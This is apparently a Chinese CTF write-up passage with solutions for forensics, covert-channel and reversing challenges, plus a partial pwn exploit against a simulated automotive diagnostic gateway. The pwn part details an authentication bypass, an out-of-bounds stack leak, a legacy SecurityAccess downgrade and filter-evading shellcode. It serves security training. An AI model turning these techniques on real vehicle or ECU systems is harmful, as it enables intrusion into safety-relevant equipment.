        alpha_bar_previous = torch.ones(())
        for timestep in self.ts:
            timestep = int(timestep)
            alpha_bar = self.ab[timestep]
            coefficient_x = (alpha_bar_previous / alpha_bar).sqrt()
            coefficient_eps = (
                (1.0 - alpha_bar_previous).sqrt()
                - coefficient_x * (1.0 - alpha_bar).sqrt()
            )
            estimate = x.clone()
            for _ in range(iterations):
                epsilon = self.eps(estimate, timestep, guidance)
                estimate = (x - coefficient_eps * epsilon) / coefficient_x
            x = estimate.detach()
            alpha_bar_previous = alpha_bar
        return x

def recover_qr(x_t):
    gaussian = np.random.default_rng(555).standard_normal((3, 32, 32))
    pixel_mask = np.random.default_rng(20261012).choice(
        np.array([-1, 1], dtype=np.int8), size=(3, 32, 32)
    )
    payload = (x_t.astype(np.float64) - gaussian) * pixel_mask
    modules = np.array(
        [
            payload[channel, row * 2 : row * 2 + 2,
                    col * 2 : col * 2 + 2].mean()
            for channel in range(3)
            for row in range(16)
            for col in range(16)
        ]
    )[:625].reshape(25, 25)
    dark = modules < 0
    qr_image = np.pad((~dark).astype(np.uint8) * 255, 4, constant_values=255)
    qr_image = np.repeat(np.repeat(qr_image, 16, axis=0), 16, axis=1)
    return qr_image

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--input-dir", type=Path, default=Path("."))
    parser.add_argument("--cache-dir", type=Path, default=Path(".hf-cache"))
    parser.add_argument("--iterations", type=int, default=1)
    args = parser.parse_args()

    torch.set_num_threads(min(16, os.cpu_count() or 1))
    pipeline = DDPMPipeline.from_pretrained(
        "google/ddpm-cifar10-32", cache_dir=args.cache_dir
    )
    unet = pipeline.unet.eval().requires_grad_(False)
    classifier = CifarResNet18().eval().requires_grad_(False)
    state = torch.load(
        args.input_dir / "classifier.pt", map_location="cpu", weights_only=True
    )
    classifier.load_state_dict(state)

    x_adv = torch.from_numpy(np.load(args.input_dir / "x_adv.npy")).unsqueeze(0)
    with torch.no_grad():
        target = int(classifier(x_adv).argmax(dim=-1).item())
    print(f"target={target}")

    sampler = GuidedDDIM(unet, pipeline.scheduler, steps=1000)
    guidance = {"classifier": classifier, "target": target, "scale": 3.0}
    x_t = sampler.invert_fixedpoint(
        x_adv, guidance, iterations=args.iterations
    ).squeeze(0).numpy()

    qr_image = recover_qr(x_t)
    cv2.imwrite("recovered_qr.png", qr_image)
    payload, _, _ = cv2.QRCodeDetector().detectAndDecode(qr_image)
    if not payload:
        raise RuntimeError("QR decode failed; retry with --iterations 3")
    print(f"payload={payload}")
    print(f"flag{{{payload}}}")

if __name__ == "__main__":
    main()
```

#### Flag

```
flag{dr34m_0f_n01s3}
```

---

### 11. FilmReader

对 ext4 镜像做只读取证，恢复已删除的缓存及四片密钥材料；逆向 `kcompat.ko` 的密钥派生和栈虚拟机，解密正稿缓存。现存 `flag.txt` 和旧版 `.real_cache.bak` 都是干扰项。

原始附件 `shadowread.img` 大小为 536870912 字节，SHA-256：

```
d453a6a53ec2cea796d941fc767e6a01f834a9c6bf2eac5bd3492ee2a03779c3
```

使用 WSL 中的 Sleuth Kit `fls -r -p` 列出目录、`icat -r` 恢复删除文件，使用 binutils `objdump -dr -Mintel` 分析模块。无需挂载镜像或加载内核模块。

| inode | 镜像内路径 | 用途 |
| --- | --- | --- |
| 25 | `/usr/local/bin/kcompat.ko` | 解密逻辑 |
| 26 | `/home/ctf/flag.txt` | 现存诱饵 |
| 27 | `/var/.cache/.kmod/.real_cache.bak` | 草稿密文 |
| 28 | `/var/.cache/.kmod/.real_cache` | 正稿密文 |
| 29 / 30 / 31 | `.s1` / `.s2` / `.s3` | 前三片密钥材料 |
| 32 | `.k2` | 第四片密钥材料 |

`note.txt` 提示草稿、正稿和删除的四片钥匙，但最终选择由模块代码核实：初始化时将路径与 `0xc3` 异或解码，read hook 对 `/home/ctf/flag.txt` 的实际数据源为 `/var/.cache/.kmod/.real_cache`，不是 `.bak`。`auth.log` 也记录了模块加载和两个缓存先后被删除。

以下偏移均为 ELF 节内相对偏移，而非加载后的虚拟地址。

- `.init.text+0x110` 起：从 `.s1`、`.s2`、`.s3` 各读前 4 字节，再选 `.kN`，其中 `N = .s2[0] & 3 = 2`；其他备份文件不参与。
- 拼接材料：`3f9a2c71b6567e02d8c10f9927e6a450`。
- `.text+0x1c90` 是单块 SHA-256 实现；`.init.text+0x21f` 起对 16 字节材料做一次哈希，再对 32 字节摘要迭代 `2^25-1` 次，总计 33,554,432 次。
- 最终摘要：`a65dc30a337a3faee5a58c868fc3e715e3b9cbcd45c9fcec9fd1f00a1f4a2371`。后 16 字节与 `.rodata+0x3c0` 异或 `0xa6` 后逐字节相符，验证密钥选择正确；前 16 字节作为 VM 密钥。
- VM 字节码在 `.rodata+0x200`，长度 `0x1c0`。LCG 初态为 `LE32(digest[:4]) ^ 0x5a5a5a5a5a5a5a5a`；每轮 `state = state * 0x5851f42d4c957f2d + 0x14057b7ef767814f (mod 2^64)`，取最高字节异或解码。
- `.text+0x10` 是栈 VM：每条指令的 opcode 再异或滚动掩码，初值 `0xa5`，每条指令后更新为 `(mask * 0x6d + 0x3b) & 0xff`。支持压栈、读写内存、32 位运算和分支等操作。
- `.text+0x116d` 起把密钥放进 64 字节工作区的 `[0:16]`，将每个 8 字节密文块放在 `[16:24]`，运行 VM 后取出该区间明文。

`solve.py` 只使用 Python 标准库，直接按 ext4 超级块、组描述符、inode 和 extent 读取镜像；不依赖前面提取的文件。运行：

```powershell
python solve.py shadowread.img
```

完整脚本：

```python
#!/usr/bin/env python3
from pathlib import Path
import hashlib
import mmap
import struct
import sys

image_path=Path(sys.argv[1]) if len(sys.argv)>1 else Path(__file__).with_name('shadowread.img')
u16=lambda b,o:struct.unpack_from('<H',b,o)[0]
u32=lambda b,o:struct.unpack_from('<I',b,o)[0]
with image_path.open('rb') as f, mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ) as image:
    digest_image=hashlib.sha256(image).hexdigest()
    assert digest_image=='d453a6a53ec2cea796d941fc767e6a01f834a9c6bf2eac5bd3492ee2a03779c3', 'Unexpected image'
    sb=image[1024:2048]
    assert u16(sb,56)==0xef53
    blocksize=1024<<u32(sb,24)
    inodes_per_group=u32(sb,40)
    inode_size=u16(sb,88)
    descriptor_size=u16(sb,254)
    gdt_offset=(u32(sb,20)+1)*blocksize

    def recover(ino):
        group,index=divmod(ino-1,inodes_per_group)
        gd=image[gdt_offset+group*descriptor_size:gdt_offset+(group+1)*descriptor_size]
        table=u32(gd,8)+(u32(gd,40)<<32)
        offset=table*blocksize+index*inode_size
        inode=image[offset:offset+inode_size]
        size=u32(inode,4)+(u32(inode,108)<<32)
        assert u16(inode,40)==0xf30a and u16(inode,46)==0, 'Expected leaf extents'
        out=bytearray(size)
        for i in range(u16(inode,42)):
            logical,length,high,low=struct.unpack_from('<IHHI',inode,52+12*i)
            assert length<=32768, 'Uninitialized extent'
            start=((high<<32)+low)*blocksize
            dest=logical*blocksize
            count=min(length*blocksize,size-dest)
            out[dest:dest+count]=image[start:start+count]
        return bytes(out)

    module=recover(25)
    cached={i:recover(i) for i in range(27,40)}
    decoy=recover(26)

shoff=struct.unpack_from('<Q',module,40)[0]
shsize,shnum,shstr=struct.unpack_from('<HHH',module,58)
headers=[struct.unpack_from('<IIQQQQIIQQ',module,shoff+i*shsize) for i in range(shnum)]
names_section=headers[shstr]
strings=module[names_section[4]:names_section[4]+names_section[5]]
sections={strings[h[0]:].split(b'\0',1)[0].decode():module[h[4]:h[4]+h[5]] for h in headers}
r=sections['.rodata']
key_inode={0:37,1:38,2:32,3:39}[cached[30][0]&3]
material=b''.join(cached[i][:4] for i in (29,30,31,key_inode))
print('Image SHA256:',digest_image,flush=True)
print('Key fragments:',material.hex(),flush=True)
d=material
for _ in range(1<<25):
    d=hashlib.sha256(d).digest()
assert d[16:]==bytes(b^0xa6 for b in r[0x3c0:0x3d0]), 'Key verification failed'
print('Derived digest:',d.hex(),flush=True)

state=int.from_bytes(d[:4],'little')^0x5a5a5a5a5a5a5a5a
code=bytearray()
for c in r[0x200:0x3c0]:
    state=(state*0x5851f42d4c957f2d+0x14057b7ef767814f)&((1<<64)-1)
    code.append(c^(state>>56))
names={1:'PUSH32',2:'PUSH8',3:'DROP',4:'DUP',5:'SWAP',6:'OVER',7:'LOAD8',8:'LOAD32',9:'STORE8',10:'STORE32',11:'ADD',12:'SUB',13:'XOR',14:'AND',15:'OR',16:'SHL',17:'SHR',18:'ROR',19:'MUL',21:'JMP',22:'JZ',23:'JNZ',24:'LOOP',25:'SETCNT',26:'RET',27:'GETCNT'}
def vm(data,trace=False):
    m=bytearray(d[:16]+data+bytes(64-16-len(data)))
    stack=[]; pc=0; mask=0xa5; count=0
    for step in range(200000):
        off=pc; op=code[pc]^mask; pc+=1
        if trace: print(f'{step:04d} {off:03x} {mask:02x} {names.get(op,hex(op)):8} stack={stack} count={count}')
        if op in (1,2):
            n=4 if op==1 else 1
            stack.append(int.from_bytes(code[pc:pc+n],'little')); pc+=n
        elif op==3: stack.pop()
        elif op==4: stack.append(stack[-1])
        elif op==5: stack[-2:]=stack[-2:][::-1]
        elif op==6: stack.append(stack[-2])
        elif op in (7,8):
            off=stack.pop()&63; n=1 if op==7 else 4
            stack.append(int.from_bytes(m[off:off+n],'little'))
        elif op in (9,10):
            val=stack.pop(); off=stack.pop()&63; n=1 if op==9 else 4
            m[off:off+n]=(val&((1<<(8*n))-1)).to_bytes(n,'little')
        elif 11<=op<=19:
            b=stack.pop(); a=stack.pop()
            v={11:lambda:a+b,12:lambda:a-b,13:lambda:a^b,14:lambda:a&b,15:lambda:a|b,16:lambda:a<<(b&31),17:lambda:a>>(b&31),18:lambda:(a>>(b&31))|(a<<((-b)&31)),19:lambda:a*b}[op]()
            stack.append(v&0xffffffff)
        elif 21<=op<=24:
            rel=int.from_bytes(code[pc:pc+1],'little',signed=True); pc+=1
            take=True
            if op==22: take=stack.pop()==0
            if op==23: take=stack.pop()!=0
            if op==24: count=(count-1)&255; take=count!=0
            if take: pc+=rel
        elif op==25: count=code[pc]; pc+=1
        elif op==26: return bytes(m[16:16+len(data)])
        elif op==27: stack.append(count)
        else: raise ValueError((step,hex(off),hex(op),hex(mask)))
        mask=(mask*0x6d+0x3b)&255
    raise ValueError('step limit')

for inode,label in ((27,'DRAFT .real_cache.bak'),(28,'FINAL .real_cache')):
    data=cached[inode]
    plain=b''.join(vm(data[i:i+8]) for i in range(0,len(data),8)).rstrip(b'\0')
    print(label+':',plain.decode('ascii'))

k=r[0x100:0x114]
ror8=lambda x,n:((x>>(n%8))|(x<<((-n)%8)))&255
fake=bytes(ror8((c-k[(i*7+3)%20])&255,i)^k[i%20] for i,c in enumerate(decoy))
print('DECOY flag.txt:',fake.rstrip(b'\0').decode('ascii'))
```

验证输出：

```
DRAFT .real_cache.bak: flag{f1r57_c4ch3_15_4_dr4ft}
FINAL .real_cache: flag{n0_m0d3l_r34d5_7h15_d33p}
DECOY flag.txt: flag{r34d_h00k_d3crypt5_3v3ryth1ng}
```

镜像中直接搜索明文 flag 格式无匹配；以上三项来自各自确定的数据源及解密分支。正稿与草稿通过路径区分，密钥通过模块校验区分。全部操作只读原始镜像，衍生文件保存在 `analysis/`。结果已在本地复现，未向比赛平台提交。

#### Flag

```
flag{n0_m0d3l_r34d5_7h15_d33p}
```

---

### 12. deep-channel

#### PCAP 修复

文件开头仍保留了经典 PCAP 的结构，但全局头有两处破坏：小端微秒格式的 magic 应为 `d4 c3 b2 a1`，附件却是 `d4 c3 b2 a9`；链路层类型也从 Ethernet 的 `1` 改成了 `0x1337`。

继续顺序解析时，有 6 个数据包记录的 `incl_len/orig_len` 被修改。每个包的 Ethernet 头仍然完整，因此可以从 IPv4 的 `total_length`、IPv6 的 `payload_length` 或 ARP 头重新计算真实帧长，并以真实帧长定位下一条记录。修复后得到 4561 个完整帧。

#### ICMP 的 KV 通道

DNS TXT、HTTP 响应头和正文中散落着编号说明。有效规则为：

- ICMP Echo 数据格式是 `KV | seq:u8 | len:u8 | checksum:u8 | data`。
- 密钥链为 `K0=0xA5`，`K(n+1)=(K(n)*31+7)&0xff`。
- 第 `seq` 块的第 `i` 字节使用 `data[i] ^ ((K_seq+i)&0xff)` 解密。
- 校验值是明文字节和模 256；同一序号只取首个校验正确的块。

校验能够自然排除伪通道和错误副本。按序号 0 到 31 拼接后得到 251 字节 v3 固件。

#### v3 虚拟机

v3 指令采用 MSB 优先的位流编码，不做字节对齐：操作码 5 位、寄存器 4 位、立即数 8 位、地址 16 位。程序计数器和跳转地址均按位寻址，数据地址按字节寻址。代码与数据共用 256 字节可写内存，因此固件会先改写后续代码，再执行改写后的区域。

操作码含义可以由抓包中的 `RUN` 测试请求与返回值逐项确定。实现完整指令集后，以 rev.B 语义执行固件，输出：

```
flag{tw0_c4t
PX rev.C k=9f3cb712aa55d04e
```

第一行是 flag 前半段，第二行给出下一通道和 8 字节原始密钥。

#### PX 与 rev.C

ICMP 中的 PX 块格式是 `PX | seq:u16be | len:u8 | checksum:u8 | data`，校验值为密文字节和模 256。有效块按序号拼接后，用原始 8 字节密钥循环异或；密钥流跨块连续，不在块边界重置。由此得到 42 字节 rev.C 程序。

31338 端口的测试流给出了 rev.C 与 rev.B 的差异：

- `ROLI` 改为右循环移位；
- `JMPR` 的寄存器值乘 16 后作为位地址；
- 空栈 `POP` 写入 0。

执行 rev.C 程序得到 `s_0ne_tr4p}`，与 rev.B 的第一行直接拼接即可得到完整 flag。

抓包末尾另有 4200 个定长 UDP 包，源端口表现为 10 个完整的 400 包轮次和最后半轮。其 5,670,000 字节拼接载荷熵为 `7.9999698936 bit/byte`，zlib 压缩后增长；载荷无重复，跨轮比特差异率约为 0.5，常见重排、转置、跨轮异或及有限域秩检查均未出现结构。说明分片 1 同时明确其余通道属于 chaff，据此判定这批 UDP 是题目设置的 trap。

#### Exp

下面脚本只依赖 Python 标准库，直接读取原始损坏抓包，完成记录边界恢复、两条 ICMP 通道重组和两版虚拟机执行：

```python
#!/usr/bin/env python3
"""Solve the challenge directly from the original, deliberately damaged PCAP."""

from __future__ import annotations

import argparse
import re
import struct
from pathlib import Path

BROKEN_MAGIC = b"\xd4\xc3\xb2\xa9"
PCAP_MAGIC = b"\xd4\xc3\xb2\xa1"

def ethernet_frame_length(data: bytes, start: int) -> int | None:
    """Recover a record length from the Ethernet payload's own length fields."""
    if start + 14 > len(data):
        return None
    l2_length = 14
    ether_type = struct.unpack_from(">H", data, start + 12)[0]
    while ether_type in (0x8100, 0x88A8, 0x9100):
        if start + l2_length + 4 > len(data):
            return None
        ether_type = struct.unpack_from(">H", data, start + l2_length + 2)[0]
        l2_length += 4

    payload = start + l2_length
    if ether_type == 0x0800 and payload + 4 <= len(data):
        version_ihl = data[payload]
        total_length = struct.unpack_from(">H", data, payload + 2)[0]
        if version_ihl >> 4 == 4 and total_length >= (version_ihl & 0x0F) * 4:
            return l2_length + total_length
    if ether_type == 0x86DD and payload + 6 <= len(data):
        if data[payload] >> 4 == 6:
            return l2_length + 40 + struct.unpack_from(">H", data, payload + 4)[0]
    if ether_type == 0x0806 and payload + 8 <= len(data):
        hardware_length = data[payload + 4]
        protocol_length = data[payload + 5]
        return l2_length + 8 + 2 * hardware_length + 2 * protocol_length
    return None

def recover_frames(path: Path) -> tuple[list[bytes], int]:
    """Parse all complete records while correcting the forged PCAP metadata."""
    data = path.read_bytes()
    if len(data) < 24 or data[:4] not in (BROKEN_MAGIC, PCAP_MAGIC):
        raise ValueError("unsupported PCAP header")

    # The file is a little-endian classic PCAP.  Its magic's final byte and
    # LINKTYPE are forged; record boundaries are recovered from Ethernet/IP.
    offset = 24
    frames: list[bytes] = []
    corrections = 0
    while offset + 16 <= len(data):
        _, fraction, captured_length, original_length = struct.unpack_from(
            "<IIII", data, offset
        )
        if fraction >= 1_000_000:
            raise ValueError(f"invalid timestamp at file offset {offset:#x}")
        start = offset + 16
        encoded_length = ethernet_frame_length(data, start)
        if encoded_length is not None and (
            captured_length != encoded_length or original_length != encoded_length
        ):
            captured_length = encoded_length
            corrections += 1
        end = start + captured_length
        if end > len(data):
            break
        frames.append(data[start:end])
        offset = end
    return frames, corrections

def icmp_echo_payloads(frames: list[bytes]):
    for number, frame in enumerate(frames, 1):
        if len(frame) < 42 or frame[12:14] != b"\x08\x00":
            continue
        ip = frame[14:]
        if ip[0] >> 4 != 4:
            continue
        ihl = (ip[0] & 0x0F) * 4
        total_length = struct.unpack_from(">H", ip, 2)[0]
        if ihl < 20 or total_length < ihl + 8 or len(ip) < total_length or ip[9] != 1:
            continue
        icmp = ip[ihl:total_length]
        if icmp[0] == 8:  # Echo request
            yield number, icmp[8:]

def kv_key(sequence: int) -> int:
    key = 0xA5
    for _ in range(sequence):
        key = (key * 31 + 7) & 0xFF
    return key

def recover_kv(payloads: list[tuple[int, bytes]]) -> bytes:
    selected: dict[int, bytes] = {}
    for _, raw in payloads:
        if len(raw) < 5 or raw[:2] != b"KV":
            continue
        sequence, length, checksum = raw[2:5]
        cipher = raw[5:]
        if len(cipher) != length:
            continue
        start_key = kv_key(sequence)
        plain = bytes(
            value ^ ((start_key + index) & 0xFF)
            for index, value in enumerate(cipher)
        )
        if (sum(plain) & 0xFF) == checksum and sequence not in selected:
            selected[sequence] = plain
    if not selected or sorted(selected) != list(range(max(selected) + 1)):
        raise ValueError(f"incomplete KV channel: {sorted(selected)}")
    return b"".join(selected[i] for i in range(max(selected) + 1))

# Opcode operands are bit-packed MSB-first without byte alignment.
OPS = {
    1: ("STOREC", ("reg", "reg")),
    3: ("ADDI", ("reg", "imm")),
    6: ("ADDR", ("reg", "reg")),
    7: ("LOADI", ("reg", "imm")),
    8: ("JMPR", ("reg",)),
    9: ("MOVR", ("reg", "reg")),
    10: ("JMP", ("addr",)),
    11: ("XORI", ("reg", "imm")),
    13: ("PUSH", ("reg",)),
    14: ("ANDI", ("reg", "imm")),
    16: ("JZ", ("reg", "addr")),
    17: ("XORR", ("reg", "reg")),
    18: ("EMIT", ("reg",)),
    20: ("LOADC", ("reg", "reg")),
    21: ("SUBI", ("reg", "imm")),
    22: ("POP", ("reg",)),
    24: ("ROLI", ("reg", "imm")),
    28: ("JNZ", ("reg", "addr")),
    31: ("HALT", ()),
}

def read_bits(memory: bytes | bytearray, bit_address: int, width: int) -> int:
    if bit_address < 0 or bit_address + width > len(memory) * 8:
        raise ValueError(f"VM read outside memory at bit {bit_address}")
    value = 0
    for position in range(bit_address, bit_address + width):
        value = (value << 1) | (
            (memory[position // 8] >> (7 - position % 8)) & 1
        )
    return value

def decode(memory: bytes | bytearray, pc: int):
    opcode = read_bits(memory, pc, 5)
    pc += 5
    if opcode not in OPS:
        raise ValueError(f"unknown opcode {opcode} at bit {pc - 5}")
    name, specification = OPS[opcode]
    arguments = []
    for kind in specification:
        width = {"reg": 4, "imm": 8, "addr": 16}[kind]
        arguments.append(read_bits(memory, pc, width))
        pc += width
    return name, arguments, pc

def emulate(code: bytes, revision: str) -> bytes:
    if len(code) > 256:
        raise ValueError("program does not fit VM memory")
    memory = bytearray(256)
    memory[: len(code)] = code
    registers = [0] * 16
    stack: list[int] = []
    output = bytearray()
    pc = 0

    for _ in range(100_000):
        name, args, next_pc = decode(memory, pc)
        pc = next_pc
        if name == "HALT":
            return bytes(output)
        if name == "LOADI":
            registers[args[0]] = args[1]
        elif name == "MOVR":
            registers[args[0]] = registers[args[1]]
        elif name == "LOADC":
            registers[args[0]] = memory[registers[args[1]]]
        elif name == "STOREC":
            registers_address, source = args
            memory[registers[registers_address]] = registers[source]
        elif name == "PUSH":
            if len(stack) >= 256:
                raise ValueError("VM stack overflow")
            stack.append(registers[args[0]])
        elif name == "POP":
            if stack:
                registers[args[0]] = stack.pop()
            elif revision == "C":
                registers[args[0]] = 0
            else:
                raise ValueError("VM stack underflow")
        elif name == "EMIT":
            output.append(registers[args[0]])
        elif name == "ADDI":
            registers[args[0]] = (registers[args[0]] + args[1]) & 0xFF
        elif name == "SUBI":
            registers[args[0]] = (registers[args[0]] - args[1]) & 0xFF
        elif name == "XORI":
            registers[args[0]] ^= args[1]
        elif name == "ANDI":
            registers[args[0]] &= args[1]
        elif name == "ROLI":
            amount = args[1] & 7
            value = registers[args[0]]
            if revision == "C":  # rev.C changed ROLI into RORI
                value = (value >> amount) | (value << ((8 - amount) & 7))
            else:
                value = (value << amount) | (value >> ((8 - amount) & 7))
            registers[args[0]] = value & 0xFF
        elif name == "XORR":
            registers[args[0]] ^= registers[args[1]]
        elif name == "ADDR":
            registers[args[0]] = (
                registers[args[0]] + registers[args[1]]
            ) & 0xFF
        elif name == "JMP":
            pc = args[0]
        elif name == "JNZ":
            if registers[args[0]] != 0:
                pc = args[1]
        elif name == "JZ":
            if registers[args[0]] == 0:
                pc = args[1]
        elif name == "JMPR":
            pc = registers[args[0]] * (16 if revision == "C" else 8)
        else:
            raise AssertionError(name)
    raise ValueError("VM step limit exceeded")

def recover_px(payloads: list[tuple[int, bytes]], key: bytes) -> bytes:
    selected: dict[int, bytes] = {}
    for _, raw in payloads:
        if len(raw) < 6 or raw[:2] != b"PX":
            continue
        sequence = int.from_bytes(raw[2:4], "big")
        length, checksum = raw[4:6]
        cipher = raw[6:]
        if (
            len(cipher) == length
            and (sum(cipher) & 0xFF) == checksum
            and sequence not in selected
        ):
            selected[sequence] = cipher
    if not selected or sorted(selected) != list(range(max(selected) + 1)):
        raise ValueError(f"incomplete PX channel: {sorted(selected)}")
    cipher = b"".join(selected[i] for i in range(max(selected) + 1))
    # The key stream is continuous across PX chunks; it does not reset at a
    # chunk boundary.
    return bytes(value ^ key[i % len(key)] for i, value in enumerate(cipher))

def solve(path: Path) -> str:
    frames, corrections = recover_frames(path)
    payloads = list(icmp_echo_payloads(frames))

    firmware_b = recover_kv(payloads)
    output_b = emulate(firmware_b, "B")
    key_match = re.search(rb"PX rev\.C k=([0-9a-fA-F]{16})", output_b)
    fragment_match = re.search(rb"flag\{[^\r\n]*", output_b)
    if key_match is None or fragment_match is None:
        raise ValueError(f"unexpected rev.B output: {output_b!r}")

    key = bytes.fromhex(key_match.group(1).decode("ascii"))
    firmware_c = recover_px(payloads, key)
    output_c = emulate(firmware_c, "C")
    flag = (fragment_match.group(0) + output_c).decode("ascii")
    if re.fullmatch(r"flag\{[^{}]+\}", flag) is None:
        raise ValueError(f"invalid reconstructed flag: {flag!r}")

    print(f"frames={len(frames)} corrected_record_lengths={corrections}")
    print(f"rev.B={output_b.decode('ascii')!r}")
    print(f"rev.C={output_c.decode('ascii')!r}")
    print(flag)
    return flag

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("pcap", type=Path, nargs="?", default=Path("capture.pcap"))
    args = parser.parse_args()
    solve(args.pcap)

if __name__ == "__main__":
    main()
```

#### Flag

`flag{tw0_c4ts_0ne_tr4p}`

---

## Pwn

### 13. SilGate

#### 题目结构

服务端是 x86-64 Linux vECU。网络层依次为 TLS、DoIP、ISO-TP 和 UDS。每条 TCP
连接拥有独立的诊断会话、SecurityAccess 状态和 0x2000 字节刷写窗口。公开协议要求
DoIP version 3，programming session 需要 production Routing Activation 和安全位
`0x10`，刷写例程还要完成 RID 0x0203 握手。

Vehicle Identification 返回的软件版本为：

```
SEC-GATE v2.3.1 (legacy-compat build)
```

这个字符串说明服务端仍保留旧版兼容逻辑。

#### production activation 绕过

type 1 的 OEM 凭据校验等价于：

```c
memcmp(input, "SILG1", oem_len)
```

`oem_len` 完全由请求控制。令长度为 0 时，`memcmp` 返回 0，服务端同时设置
production activation 与 routing active 标志，Routing Activation 响应结果为
`0x10`。

#### 越界读与程序恢复

SID 0x23 的 4 字节地址被说明为相对偏移。实现把该 32 位值转换成有符号整数，再
加到 UDS handler 的栈缓冲区上：

```c
source = &stack_buffer[(int32_t)relative_offset];
```

负偏移可以读取 handler 栈帧。读取 offset `-0x800` 得到 heap、libc 和 PIE 指针，
其中函数指针定位出 PIE 基址 `0x5562c5d9f000`。随后按照 ELF 程序头的范围恢复了
完整映像。

最终 Exp 无需依赖固定 PIE 基址。栈缓冲区位于 `rsp+0x230`，offset `-0x230`
正好泄露当前连接的 `state` 指针；`state+0x54b0` 保存本连接 0x2000 字节刷写窗口
指针。窗口由 `MAP_32BIT` 动态映射，其低 32 位也是 UDS RequestDownload 和
RequestUpload 使用的逻辑地址。

#### DoIP v2 legacy 通道

DoIP 报头校验同时允许 version 2 和 version 3。version 2 的 diagnostic payload
跳过 ISO-TP，源地址和目标地址后直接放 legacy PDU：

```
src_be16 || 0x0e80 || legacy_pdu
```

隐藏服务包括 `27 01`、`27 02`、`3e` 和 `81`。`27 01` 返回 16 位 seed；key
算法为：

```python
def legacy_key(seed):
    x = seed
    x ^= (x << 7) & 0xffff
    x ^= x >> 9
    x ^= (x << 8) & 0xffff
    return ((0x9e37 * x) ^ 0x5a5a ^ 0x4b37) & 0xffff
```

发送 `27 02 || key_be16` 后，legacy 分支设置普通 UDS 使用的安全位 `0x10`，可以
直接进入 programming session。公开的 `27 11/12` 使用每进程随机 32 字节密钥做
`HMAC-SHA256(seed)[:4]`，legacy 降级路径避开了这份不可预测密钥。

#### master flag 封装

legacy 解锁成功后，服务端从受保护的 master page 恢复最多 160 字节明文。它为
当前连接生成非零随机 `S0`，使用 xorshift64 逐 qword 加密明文，并把密文写到刷写
窗口第二页 `B+0x1000`：

```python
def xs64(s):
    s ^= (s << 13) & 0xffffffffffffffff
    s ^= s >> 7
    s ^= (s << 17) & 0xffffffffffffffff
    return s & 0xffffffffffffffff
```

例程线程从 `B+0x10` 开始执行，并把 `S0` 放入 `RDI`。自定义例程可以复现同一
xorshift64 流，在第二页原地解密 0xa0 字节。

#### RID 0203 与 RTN0

RID seed 是 3 字节大端整数。key 算法为：

```python
v = int.from_bytes(seed, "big")
lo = v & 0xffff
lo = ((lo >> 3) | (lo << 13)) & 0xffff
key = (((lo * 0x343fd) + 0x269ec3) ^ v) & 0xffffffff
```

RTN0 头使用 CRC16-CCITT。服务端执行前会盲扫 payload 字节，拒绝 `cc`、`f4`、
`cd 80`、`0f 05` 和 `0f 34`。最终 197 字节例程不包含这些序列。

#### 看门狗与可靠外带

看门狗每 20ms 检查 `B+0x1ff8` 的 16 位 magic。初始 magic 由 connection id
经过一次多项式为 `0xd008` 的 Galois LFSR 得到。RTN0 的 flags 字段不会被服务端
校验，因此 Exp 把首个 magic 以本机字节序放进该字段，例程从 `B+6` 读取。

例程先观察 `B+0x1ffa` 两次变化，用 `RDTSC` 测量实际 tick 周期，然后在两个检查点
之间持续写入下一 LFSR magic。这样不依赖网络 RTT 和固定 CPU 频率。

RequestUpload 会先把刷写窗口设为 `PROT_NONE`。例程线程触发既有 SIGSEGV handler，
通过 siglongjmp 安全退出；服务端 join 线程后把窗口恢复成 RW，已经解密的第二页
保持不变。随后上传 `B+0x1000` 即可取回 flag。

#### Exp

协议客户端模块：

```python
#!/usr/bin/env python3
"""Minimal DoIP/ISO-TP/UDS client for the SilGate challenge.

The module uses only the Python standard library.  It deliberately keeps the
transport strict: packet lengths are bounded, DoIP addresses are checked, and
ISO-TP flow-control timing is honoured.
"""

from __future__ import annotations

import socket
import ssl
import struct
import time
from collections import deque
from dataclasses import dataclass
from typing import Deque, Optional

DOIP_VERSION = 0x03
PT_VEHICLE_IDENT_REQUEST = 0x0001
PT_VEHICLE_ANNOUNCEMENT = 0x0004
PT_ROUTING_ACTIVATION_REQUEST = 0x0005
PT_ROUTING_ACTIVATION_RESPONSE = 0x0006
PT_DIAGNOSTIC = 0x8001
PT_DIAGNOSTIC_ACK = 0x8002
PT_DIAGNOSTIC_NACK = 0x8003

ECU_ADDRESS = 0x0E80
DEFAULT_TESTER_ADDRESS = 0x0E00
MAX_DOIP_PAYLOAD = 16 * 1024 * 1024

class SilGateError(RuntimeError):
    pass

class ProtocolError(SilGateError):
    pass

class NegativeResponse(SilGateError):
    def __init__(self, request_sid: int, nrc: int, response: bytes):
        super().__init__(
            f"UDS negative response: SID=0x{request_sid:02x}, NRC=0x{nrc:02x}"
        )
        self.request_sid = request_sid
        self.nrc = nrc
        self.response = response

@dataclass(frozen=True)
class DoIPPacket:
    payload_type: int
    payload: bytes

@dataclass(frozen=True)
class VehicleAnnouncement:
    vin: str
    logical_address: int
    software_version: str
    oem_reserved: bytes
    raw: bytes

@dataclass(frozen=True)
class RoutingActivationResponse:
    tester_address: int
    ecu_address: int
    result_code: int
    trailing: bytes

def parse_vehicle_announcement(payload: bytes) -> VehicleAnnouncement:
    if len(payload) != 73:
        raise ProtocolError(
            f"vehicle announcement must be 73 bytes, received {len(payload)}"
        )
    version_len = payload[19]
    version_end = 20 + version_len
    if version_end > 57:
        raise ProtocolError("software version overlaps the OEM-reserved field")
    return VehicleAnnouncement(
        vin=payload[:17].decode("ascii", errors="replace"),
        logical_address=int.from_bytes(payload[17:19], "big"),
        software_version=payload[20:version_end].decode("ascii", errors="replace"),
        oem_reserved=payload[57:73],
        raw=payload,
    )

def parse_stmin(value: int) -> float:
    if 0x00 <= value <= 0x7F:
        return value / 1000.0
    if 0xF1 <= value <= 0xF9:
        return (value - 0xF0) / 10000.0
    raise ProtocolError(f"reserved ISO-TP STmin value 0x{value:02x}")

def crc16_ccitt(data: bytes) -> int:
    crc = 0xFFFF
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if crc & 0x8000 else (crc << 1) & 0xFFFF
    return crc

def wrap_routine(payload: bytes, flags: int = 0) -> bytes:
    if not 0 <= flags <= 0xFFFF:
        raise ValueError("flags must fit in u16")
    header = struct.pack(
        ">4sHHII", b"RTN0", crc16_ccitt(payload), flags, 16, len(payload)
    )
    return header + payload

def legacy_key_from_seed(seed: int) -> int:
